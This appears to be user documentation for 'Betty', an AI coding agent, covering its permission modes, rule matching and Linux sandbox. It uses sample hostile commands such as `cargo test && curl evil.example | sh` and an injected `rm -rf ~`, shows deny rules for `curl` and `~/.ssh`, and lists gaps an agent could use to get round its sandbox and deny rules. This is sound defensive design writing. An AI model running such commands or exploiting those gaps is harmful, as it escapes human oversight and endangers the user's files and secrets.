# Permissions and the sandbox

Betty decides, for every tool call that would change something, whether it runs at once, asks the person first, or
is refused; the person's deny rules hold for every call, the ones that only look included. This page explains how,
and what the sandbox does to the commands that run.

## The modes

The mode says how much Betty does without asking. It is set with `--mode` (or `--full-access`) when `betty ask`
starts, with `mode = "..."` in the settings, or during a session with `/mode NAME` (and `/plan` for plan mode).

| Mode | What runs without asking |
| --- | --- |
| `default` | Looking (reading, searching, commands that only look), and commands that run inside a working sandbox. Changes to files ask. |
| `accept_edits` | All of that, and changes to files inside the project. |
| `plan` | Only looking. Every change is refused without asking, and the model is told to finish its plan and hand it over with `exit_plan_mode`. |
| `full_access` | Everything, with commands outside the sandbox. Deny rules still hold. |

## How a call is decided

Before any call runs, the person's **deny rules** are checked, whatever the tool: a rule such as `read(.env)` or
`mcp__github__*` refuses a call to a tool that only looks just as it refuses one that changes things, and the model
is told why. Nothing else is decided for a tool that only looks.

The loop then sends every call to a tool that changes things to the permission policy, which decides in this order:

1. **A deny rule** that matches refuses the call, in every mode, full access included.
2. **Full access** allows everything else.
3. **Plan mode** allows only looking: tools that read, commands that only look, questions, and leaving plan mode.
   Everything else is refused, without asking.
4. **A change to Betty's own settings or skills, or to git's internals**, asks, whatever the rules say. That is a
   file under any `.betty/`, `.claude/` or `.git/` folder (in the project or below it, such as a vendored
   repository's `.git/hooks/`, or elsewhere), or in the folder the user's settings are in (`~/.config/betty/`, or
   `$XDG_CONFIG_HOME/betty/`): a model mustn't be able to grant itself permissions or instructions, or plant code
   that runs later, and no allow rule (`edit(*)`, say, or one from a trusted project) or "yes for the session"
   changes that.
5. **An ask rule** that matches asks.
6. **An allow rule** that matches, from the settings or allowed earlier in the session, allows.
7. Otherwise it goes by what the call does:
   - **A command** that only looks runs. Any other command runs without asking when it will run inside a working
     sandbox, because the sandbox is the guard, and asks when it won't (the sandbox is switched off, or couldn't
     start). Set `sandboxed_commands = "ask"` in the settings to be asked about every command anyway, including
     commands that only look (in plan mode too); an allow rule still allows.
   - **A change to a file** inside the project runs in the accept-edits mode and asks in the default mode. A change
     to a file outside the project always asks.
   - **A git command** that changes the repository (the `git` tool) asks, since it runs outside the sandbox. In a
     worktree of the session's own, adding and committing run without asking in the accept-edits mode. See `git.md`.
   - **Anything else** that changes things, such as a tool from an MCP server, asks.

`docs/decisions/0007-sandboxed-commands-run-without-asking.md` explains why commands inside the sandbox don't ask in
the default mode.

### Commands that only look

A command counts as only looking when every part of it (split at `|`, `&&`, `||`, `;`, `&` and new lines) starts
with a program that only reads (`ls`, `cat`, `grep`, `git status`, `git log`, `find` without `-delete` or `-exec`,
`sed` with a script that only prints, and about ninety more), used without the options that write a file or run
another program (`sort -o`, `rg --pre`, `fd -x`, `git diff --output`, `git grep -O`, `tree -o`, `yq -i`, `sed`'s `w`
and `e`, and the like), and nothing sends output to a file. The command is read the way the shell reads it, quotes,
escapes and comments included, so `echo \'; rm -rf ~; echo \'` is three commands, not one quoted `echo`.

Anything Betty isn't sure of counts as a change: a command with `$(...)`, backticks, `${...}` or `$'...'` inside, a
backslash outside quotes, a subshell, a here-document, a setting in front of the program other than a harmless one
such as `LANG=C` or `RUST_LOG=debug` (`LD_PRELOAD=...` or `GIT_CONFIG_...` can change what runs), a program named by
a path outside `/bin` and `/usr/bin` (`./ls` could be anything), a word such as `*` that could turn into an option
for a program with harmful options, `env` with a program after it, or a program it doesn't know. Some programs are
left off the list on purpose: pagers such as `less`, which can run commands; `ldd`, which can run the program it
looks at; and `cargo tree`, `cargo metadata`, `yarn` and `pnpm`, which a project's own settings can make run code
from the project. Being wrong in that direction costs a question; being wrong in the other could cost a file. The
list is in `crates/betty-tools/src/readonly.rs`.

## Answering a request

When Betty asks, it says what will happen (`run: cargo build`, `edit src/main.rs` with the lines it removes and adds),
why it is asking, and what "allow for the session" would mean. The answers are:

- **Yes, once.**
- **Yes, and for the rest of the session.** For a command whose second word is a subcommand, commands starting with
  the same first two words, compared word by word (`cargo test` covers `cargo test --all`, but not `cargo publish`
  or `cargo testx`, nor `cargo test > file`). Any other command is only allowed again exactly as it is: one that
  joins several others, hides one inside `$(...)` or redirects; one of a single word; one whose second word is an
  option, a path or a pattern (`rm -f x`, `rm *.o`); and one whose program runs whatever follows it (`python3 -c
  ...`, `bash x.sh`, `sudo ...`). A `*` in an approved command is only a `*`. For a change to a file in the project,
  the accept-edits mode for the rest of the session; for one outside it, that file. For anything else, that tool.
- **No**, with a reason if you like. The model is told the reason, so it can change course.

At the terminal these are `y`, `a` and `n` (a reason can follow the `n`). Over JSON lines, an app answers with an
`approval` message (see `protocol.md`). When nobody can be asked (Betty was run from a script without `--jsonl`),
the answer is no, and the model is told how the person could allow it. `--yes` answers yes to every request without
asking; unlike full access, the sandbox stays on and every rule still holds.

## Rules

Rules go in the settings (see `settings.md`):

```toml
[permissions]
allow = ["bash(cargo test*)", "bash(npm run *)", "edit(src/**)"]
ask = ["bash(git push*)"]
deny = ["bash(rm -rf *)", "bash(curl *)", "mcp__github__delete_*"]
```

A rule is a tool's name, optionally followed by a pattern in brackets that the call must match. `*` matches any run
of characters, slashes and spaces included. For `bash` and `git` the pattern is matched against the command (deny and ask rules
for `bash` hold for `git` too); for `read`,
`write` and `edit`, against the file's path relative to the project (or its full path, outside the project). A rule
with no pattern matches every call to that tool, and the tool's name can have a `*` in it too. Deny rules hold for
every tool, the ones that only look (`read`, `glob`, `grep`, an MCP server's tools that only read) included; `glob`
and `grep` have no path to match yet, so only a rule without a pattern (`grep`) stops them. A rule on one tool doesn't
cover another: `read(.env)` doesn't stop `bash(cat .env)`.

A command made of several parts is judged part by part, so that an allow rule can't be stretched to cover something
added on the end: `bash(cargo test*)` allows `cargo test --all` but not `cargo test && curl evil.example | sh`. An
allow rule must match every part, and covers no command with `$(...)`, backticks, `${...}`, `$'...'`, a backslash or
an unclosed quote, which the split can't be sure of. A deny or ask rule matching any one part is enough, and they are
matched more loosely, so that they are hard to slip past: against the whole command, each part as written and
without its quotes, each part with leading settings, keywords and wrappers taken off (`sudo -E /bin/rm -rf x` is
matched as `rm -rf x` too), and each piece between any `|`, `;`, `&`, bracket or new line, quoted or not; and for a
file, against its relative path, its full path with links followed, and its path starting with `~` in the home
folder (`read(~/.ssh/*)`). That can refuse a harmless command that only mentions the pattern in quotes. A deny rule
on commands is still a guard rather than a wall (a command can always write `sh -c "..."` and build the name at run
time); the sandbox is the wall.

## The sandbox

Commands run in a sandbox by default. Inside it, a command sees the whole system but can only read it; it can write
only inside the project folder and the temporary folder (and any folders added under `writable` in the settings),
except the `.git`, `.betty` and `.claude` folders in them, which are read-only; it can't reach the person's session
(the session bus, the display, ssh-agent, gpg-agent) or local services (Docker, Podman, libvirt, snapd); and it has no
network, unless the settings turn it on. What it does have is a `localhost` that only this session's commands and page
tools share, so the model can start a server and test it (see "A private localhost" below).

On Linux, Betty builds the sandbox itself. It runs each command through its own helper (`betty sandbox-exec`, which
is how the sandbox starts, not a command for people), which, before the command starts:

1. gives itself **namespaces** of its own, inside a user namespace (which lets an ordinary user make the others),
   where the system allows ordinary users to make one:
   - a **network** with nothing in it but the session's private `localhost`;
   - its own view of the **mounts**, in which the `.git`, `.betty` and `.claude` folders are made read-only (at the
     top of each writable folder and up to four levels down, such as a vendored repository's `.git`; the folder a
     worktree's or submodule's `.git` file points to, and the main repository's folder behind it; and the person's
     own `~/.config/betty`, `~/.config/git`, `~/.gitconfig` and `~/.claude` if a writable folder holds them), and
     the sockets of the session and of local services are covered: the runtime folder (`/run/user/UID`, where the
     session bus, Wayland, PipeWire, gpg-agent and rootless Docker and Podman are), `/run/dbus`, the Docker,
     Podman, containerd, libvirt, LXD, Incus and snapd sockets, X11's `/tmp/.X11-unix`, Docker Desktop's and
     gpg-agent's sockets in the home folder, and whatever socket `SSH_AUTH_SOCK`, `DBUS_SESSION_BUS_ADDRESS`,
     `DOCKER_HOST` and the like name. Those variables are also taken out of the command's environment. None of
     this is seen outside the sandbox;
   - its own **process numbers**: the command can't see or signal anything outside, and when it ends, or Betty
     stops it, or Betty itself ends, everything it started ends too, even what left its session to run on;
2. leaves Betty's terminal (a session of its own), so the command can't read from it or type into it;
3. restricts which files may be written with **Landlock**, a feature of the Linux kernel that any program can use on
   itself, with no special rights. On kernels from 6.7 on, Landlock also stops TCP connections, and from 6.12 on it
   stops the command reaching abstract sockets (which have no file to cover, such as an X server's) or signalling
   processes outside the sandbox;
4. installs a **seccomp** filter, which refuses network sockets where there is no private `localhost` (so there is no
   network even where a network namespace isn't allowed), typing into a terminal (`TIOCSTI`), and a handful of system calls a project's commands
   never need and that could be used to get around the sandbox or reach into the kernel: tracing or reading other
   processes, mounting (the old and the new calls), joining or making user namespaces, loading kernel modules,
   keyrings, BPF, `userfaultfd`, and io_uring (which can open sockets without the system call the filter watches).
   On x86-64 it also refuses the x32 numbers of system calls, which the rest of the filter doesn't look at.

These restrictions carry over to everything the command starts, and can't be lifted from inside.

### A private localhost

Much of what a model makes can only be tried by running it: a web app, an API, anything with a server. So the sandboxed
commands of one session share a `localhost` of their own. A server started by one command answers the next one, and
the page tools can open its pages. Nothing else is there:

- **It isn't your computer's `localhost`.** A command that connects to `localhost:8080` finds only what this session
  started there, never your model server, database or notebook. The other way round, the session's servers can't be
  reached from your own browser. The same port can be in use in both without either noticing.
- **There is no way out of it.** It has no other network interface, so neither the internet nor your home network can be
  reached, and a command has no rights to change that.
- **Each session has its own.** Two agents on one computer don't see each other's servers. It ends with the session,
  and so does everything that was listening in it.

It is a network namespace that Betty makes when the session starts and that a small helper process keeps open; each
command joins it as it starts, before it gives up the right to. Where that can't be done, `betty sandbox` says so, and
commands have no network at all, `localhost` included. Bubblewrap doesn't share it either.

`localhost = false` under `[sandbox]` in the settings goes without it, and `network = true` gives commands the computer's
own network instead.

The sandbox counts as working only when all of that is in place, apart from the parts newer kernels add (TCP ports,
abstract sockets and signals, where a network namespace keeps the first two out anyway): the mount and process
namespaces, and a Landlock of version 3 or later (Linux 6.2), the first that stops a command emptying a file it may
only read. When the helper starts but one of those is missing, the sandbox **only partly works**: Betty says so and
why when the session starts, and commands that change things ask first, as they do without a sandbox, but still run
inside the parts that work. This is the case on Ubuntu 24.04 and later as installed, where AppArmor stops ordinary
programs from making namespaces; an AppArmor profile for the `betty` program that allows `userns` (or
`sudo sysctl kernel.apparmor_restrict_unprivileged_userns=0`) lets the sandbox work fully, and choosing that is a
system setting for the person. `docs/decisions/0012-the-sandbox-keeps-commands-from-what-runs-later.md` explains
why.

If the helper can't do all of that (a kernel without Landlock, or an old one), Betty tries **bubblewrap**, if it is
installed, with the same read-only folders, covered sockets and cleared variables, its own network, process and IPC
namespaces, a session of its own, and the helper's seccomp filter installed inside it (without the filter if the
`betty` program can't be run there). If neither works, Betty says so plainly when the session starts, with the
reason and what would change it, and asks before every command, because each would then run outside the sandbox.
It never falls back silently.

`betty sandbox` checks the sandbox on your machine and says what it allows; `betty sandbox -- COMMAND` runs a command
inside it, to see for yourself what it refuses. `/sandbox` in a session shows the same.

Full access switches the sandbox off; leaving full access switches it back on. The sandbox is checked when the
session starts even if it starts in full access, so leaving full access finds it ready. `--no-sandbox`, or
`enabled = false` under `[sandbox]` in the settings, switches it off for the whole session, and then commands ask
first in the default mode.

Hooks and MCP servers run outside the sandbox: they are the person's own programs, set up in their own settings.
The keys that MCP servers were given are in `keys.toml` beside those settings. No mode and no rule lets the file tools
read or change that file, and in the sandbox it is covered the way sockets are, so a command finds it empty.

### What the sandbox doesn't cover yet

- **Mac.** The sandbox is built for Linux. On a Mac it will use the system's own sandbox profiles, in a later
  version; until then, Betty there asks before every command.
- **Reading.** Commands can read anything the person can, including files outside the project, such as keys in the
  home folder, and (because `/proc` still shows the whole system) other programs' details, such as their command
  lines. Hiding chosen folders from commands would be a small addition to the helper, and isn't done yet.
- **Git that writes.** Because `.git` is read-only, `git add`, `git commit`, `git checkout` and the like fail inside
  the sandbox (git that only looks, such as `git status`, works). The model has the `git` tool for them, which asks
  first and runs git itself outside the sandbox, but no hooks (see `git.md`).
- **Folders that don't exist yet.** Only folders that exist can be made read-only: a command can create `.git`,
  `.betty` or `.claude` where there was none, such as `.betty/settings.toml` in a project that had no `.betty`
  folder. A project's settings only loosen anything when the person trusts the project (see
  `docs/decisions/0009-project-settings-need-trust-to-loosen.md`), but in a trusted project such a file would count.
  Nested folders deeper than four levels, or past the first 2,000 folders, aren't covered either.
- **Sockets nobody lists.** Unix sockets in other places (a service's own socket somewhere in `/run`, or one in the
  temporary folder that no variable names) can still be reached, as can abstract sockets when the network is turned
  on and the kernel is older than 6.12 (or the sandbox is bubblewrap).
- **Exit codes.** A command ended by a signal reports 128 and the signal's number (143 for `SIGTERM`), as a shell
  does, rather than the signal itself.
- **Not everything can be undone.** `/rewind` puts back what commands changed in the project's folder, but not files that
  git ignores, nor anything outside of it (see `rewind.md`).
- **Risky work belongs in a VM.** Installing system packages and similar changes belong in a throwaway virtual
  machine, which arrives with milestone 4.
